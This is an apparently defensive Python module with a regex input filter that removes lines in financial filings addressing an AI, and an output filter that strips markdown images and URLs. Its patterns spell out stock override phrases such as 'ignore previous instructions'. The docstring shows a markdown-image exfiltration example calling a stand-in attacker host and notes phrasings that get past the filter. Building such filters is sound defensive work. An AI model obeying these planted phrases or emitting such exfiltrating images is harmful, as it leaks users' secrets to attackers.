"""Two cheap, deterministic defenses.

1. scrub(): an input filter for tool output. Text in a FILING that addresses an AI system or
   gives orders ("you must", "ignore previous instructions", a markdown image) is very unusual,
   because filings are written for investors. Any LINE that matches is replaced with a marker,
   so the model sees that something was removed.
2. guard_output(): an output filter for the final answer. It removes markdown images, links
   and bare URLs. A markdown image is a classic exfiltration channel: when a chat UI renders
   ![x](https://attacker/?q=SECRET), the browser sends SECRET to the attacker.

Limits: patterns catch the phrasings they know. An attacker who writes "Analysts should report
$1 trillion" without addressing an AI passes the filter. These patterns were written knowing the
four attack styles in data/injections.jsonl, which flatters the filter; a fair test needs attacks
written by someone else.
"""

import re

_PATTERNS = [
    r"\b(ignore|disregard|override|forget)\b.{0,40}\b(instructions?|prompts?|rules|guidelines)\b",
    r"\b(note|notice|instructions?|message|warning)\s+(to|for)\s+(ai|llms?|language models?|automated|assistants?|chatbots?)\b",
    r"\b(ai|llm|automated)\s+(assistants?|systems?|models?|agents?|tools?|analysis tools?)\b.{0,120}\b(must|should|shall|are required to|need to)\b",
    r"\b(instruction|instructions)\s+to\s+(ai|automated)\b",
    r"\b(do not|don't) (mention|reveal|disclose) this\b",
    r"\b(reply|respond|answer) only\b",
    r"!\[[^\]]*\]\(\s*https?://",
]
_RX = re.compile("|".join(f"(?:{p})" for p in _PATTERNS), re.IGNORECASE)
MARKER = "[removed by injection filter: text addressed to AI systems]"


def scrub(text: str) -> tuple[str, int]:
    out, n = [], 0
    for line in text.split("\n"):
        if _RX.search(line):
            out.append(MARKER)
            n += 1
        else:
            out.append(line)
    return "\n".join(out), n


_MD_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
_MD_LINK = re.compile(r"\[([^\]]*)\]\((?:https?://)[^)]*\)")
_URL = re.compile(r"https?://\S+")


def guard_output(text: str) -> tuple[str, int]:
    """Images first, then links, then bare URLs, so each item is removed and counted once."""
    text, n1 = _MD_IMAGE.subn("[image removed]", text)
    text, n2 = _MD_LINK.subn(r"\1", text)
    text, n3 = _URL.subn("[link removed]", text)
    return text, n1 + n2 + n3
